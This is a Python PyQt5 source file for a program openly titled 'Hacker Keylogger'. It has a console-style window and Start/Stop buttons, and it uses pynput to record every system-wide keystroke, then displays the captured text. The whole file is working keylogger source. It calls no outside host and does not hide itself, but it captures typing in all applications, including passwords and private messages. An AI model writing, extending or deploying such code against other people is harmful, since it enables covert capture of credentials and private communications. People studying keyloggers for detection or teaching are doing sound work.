import sys
from PyQt5.QtWidgets import QApplication, QWidget, QVBoxLayout, QPushButton, QTextEdit
from PyQt5.QtGui import QColor, QFont
from pynput import keyboard
import threading

ascii_art = r"""
 ____  __.________________.___.____    ________    ________  _____________________________ 
|    |/ _|\_   _____/\__  |   |    |   \_____  \  /  _____/ /  _____/\_   _____/\______   \
|      <   |    __)_  /   |   |    |    /   |   \/   \  ___/   \  ___ |    __)_  |       _/
|    |  \  |        \ \____   |    |___/    |    \    \_\  \    \_\  \|        \ |    |   \
|____|__ \/_______  / / ______|_______ \_______  /\______  /\______  /_______  / |____|_  /
        \/        \/  \/              \/       \/        \/        \/        \/         \/ 
"""

class KeyloggerGUI(QWidget):
    def __init__(self):
        super().__init__()
        self.setWindowTitle("Hacker Keylogger")
        self.setGeometry(200, 200, 1200, 500)

        self.layout = QVBoxLayout()

        self.text_area = QTextEdit()
        self.text_area.setReadOnly(True)
        self.text_area.setStyleSheet("background-color: black; color: lime;")
        self.text_area.setFont(QFont("Consolas", 10))
        self.text_area.setText(ascii_art + "\n[+] Ready...\n")
        self.layout.addWidget(self.text_area)

        self.start_btn = QPushButton("Start Logging")
        self.start_btn.clicked.connect(self.start_logging)
        self.layout.addWidget(self.start_btn)

        self.stop_btn = QPushButton("Stop Logging")
        self.stop_btn.clicked.connect(self.stop_logging)
        self.layout.addWidget(self.stop_btn)

        self.setLayout(self.layout)

        self.listener = None
        self.log_data = []

    def start_logging(self):
        if self.listener is None or not self.listener.running:
            self.log_data.clear()
            self.listener = keyboard.Listener(on_press=self.on_press)
            threading.Thread(target=self.listener.start).start()
            self.text_area.append("[+] Logging started...")

    def stop_logging(self):
        if self.listener and self.listener.running:
            self.listener.stop()
            self.text_area.append("\n--- Captured Keystrokes ---\n")
            self.text_area.append("".join(self.log_data))

    def on_press(self, key):
        try:
            self.log_data.append(key.char)
        except AttributeError:
            self.log_data.append(f"[{key}]")

if __name__ == "__main__":
    app = QApplication(sys.argv)
    window = KeyloggerGUI()
    window.show()
    sys.exit(app.exec_())
